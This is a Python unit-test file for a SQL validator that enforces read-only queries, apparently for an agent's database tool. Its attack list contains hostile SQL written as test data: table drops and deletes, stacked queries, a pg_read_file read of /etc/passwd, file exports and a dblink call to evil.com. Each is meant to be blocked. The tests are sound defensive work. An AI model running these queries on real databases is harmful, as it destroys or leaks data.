"""
Unit tests for sql_guard AST validation (attack suite >=30 and legitimate suite >=10).

Role in the system : Verifies M3 security acceptance criteria for read-only SQL enforcement.
Read this after    : backend/app/mcp_servers/sql_guard.py
Key functions      : test_sql_guard_blocks_all_attack_queries,
                     test_sql_guard_allows_legitimate_view_queries,
                     test_sql_guard_enforces_and_clamps_limit
Design notes       : Uses parametrized suites so every blocked attack vector is named clearly.
"""

import pytest

from app.mcp_servers.sql_guard import SQLGuardError, validate_and_rewrite_sql

ATTACK_QUERIES: list[str] = [
    "",
    "   ",
    "DROP TABLE campaigns",
    "DROP VIEW v_campaigns",
    "DELETE FROM daily_metrics WHERE id = 1",
    "UPDATE campaigns SET daily_budget = 99999",
    "INSERT INTO clients (name, industry) VALUES ('evil', 'spam')",
    "ALTER TABLE campaigns ADD COLUMN hacked text",
    "TRUNCATE TABLE daily_metrics",
    "CREATE TABLE pwned (x int)",
    "COPY campaigns TO '/tmp/leak.csv'",
    "VACUUM campaigns",
    "CALL pg_sleep(5)",
    "GRANT ALL ON campaigns TO public",
    "REVOKE SELECT ON v_campaigns FROM readonly_agent",
    "SELECT * INTO temp_copy FROM v_campaigns",
    "SELECT * FROM v_campaigns FOR UPDATE",
    "SELECT * FROM v_campaigns; DROP TABLE clients",
    "SELECT 1; SELECT * FROM v_campaigns",
    "SELECT * FROM v_campaigns -- trailing comment",
    "SELECT * FROM v_campaigns /* block comment */",
    "SELECT /*+ hint */ * FROM v_campaigns",
    "SELECT pg_sleep(10) FROM v_campaigns",
    "SELECT pg_catalog.pg_sleep(5)",
    "SELECT pg_read_file('/etc/passwd')",
    "SELECT lo_export(1234, '/tmp/out')",
    "SELECT dblink('host=evil.com', 'SELECT 1')",
    "SELECT current_setting('is_superuser')",
    "SELECT version()",
    "SELECT * FROM information_schema.tables",
    "SELECT * FROM pg_catalog.pg_tables",
    "SELECT * FROM pg_stat_activity",
    "SELECT * FROM campaigns",
    "SELECT * FROM clients",
    "SELECT * FROM proposed_actions",
    "SELECT campaign_id FROM v_campaigns UNION SELECT id FROM clients",
    "WITH bad AS (SELECT * FROM daily_metrics) SELECT * FROM bad",
    "SELECT * FROM (SELECT * FROM agent_runs) AS sub",
    "WITH d AS (DELETE FROM campaigns RETURNING *) SELECT * FROM d",
    "SELECT * FROM other_db.public.v_campaigns",
]

LEGITIMATE_QUERIES: list[str] = [
    "SELECT * FROM v_campaigns",
    "SELECT campaign_id, campaign_name, daily_budget FROM v_campaigns WHERE client_id = 1",
    "SELECT channel, SUM(spend) AS total_spend FROM v_daily_metrics GROUP BY channel",
    (
        "SELECT c.campaign_name, SUM(m.conversions) "
        "FROM v_campaigns c JOIN v_daily_metrics m ON c.campaign_id = m.campaign_id "
        "GROUP BY c.campaign_name"
    ),
    (
        "WITH recent AS (SELECT campaign_id, spend FROM v_daily_metrics "
        "WHERE date >= '2026-12-01') "
        "SELECT campaign_id, SUM(spend) FROM recent GROUP BY campaign_id"
    ),
    (
        "SELECT campaign_id, spend FROM v_daily_metrics WHERE channel = 'meta_ads' "
        "UNION ALL "
        "SELECT campaign_id, spend FROM v_daily_metrics WHERE channel = 'youtube'"
    ),
    "SELECT * FROM public.v_campaigns WHERE status = 'active'",
    "SELECT * FROM v_daily_metrics ORDER BY spend DESC LIMIT 25",
    "SELECT * FROM v_campaigns;",
    "SELECT COUNT(*) AS cnt FROM v_daily_metrics WHERE conversions = 0",
    (
        "SELECT campaign_id, AVG(roas) AS avg_roas "
        "FROM v_daily_metrics GROUP BY campaign_id HAVING AVG(roas) > 2.0"
    ),
    "SELECT * FROM v_campaigns WHERE campaign_name = 'Test -- safe literal'",
]


@pytest.mark.parametrize("query", ATTACK_QUERIES)
def test_sql_guard_blocks_all_attack_queries(query: str) -> None:
    """Verify every SQL injection, DML, DDL, catalog, and smuggling string is rejected."""
    assert len(ATTACK_QUERIES) >= 30
    with pytest.raises(SQLGuardError):
        validate_and_rewrite_sql(query, max_rows=500)


@pytest.mark.parametrize("query", LEGITIMATE_QUERIES)
def test_sql_guard_allows_legitimate_view_queries(query: str) -> None:
    """Verify valid analytical SELECT queries against allowed views pass validation."""
    assert len(LEGITIMATE_QUERIES) >= 10
    rewritten = validate_and_rewrite_sql(query, max_rows=500)
    assert "LIMIT" in rewritten.upper()


def test_sql_guard_enforces_and_clamps_limit() -> None:
    """Verify missing LIMIT is added and excessive LIMIT is clamped to max_rows."""
    no_limit = validate_and_rewrite_sql("SELECT * FROM v_campaigns", max_rows=500)
    assert no_limit.endswith("LIMIT 500")

    preserved = validate_and_rewrite_sql("SELECT * FROM v_campaigns LIMIT 15", max_rows=500)
    assert "LIMIT 15" in preserved

    clamped = validate_and_rewrite_sql("SELECT * FROM v_campaigns LIMIT 9999", max_rows=500)
    assert "LIMIT 500" in clamped
    assert "9999" not in clamped
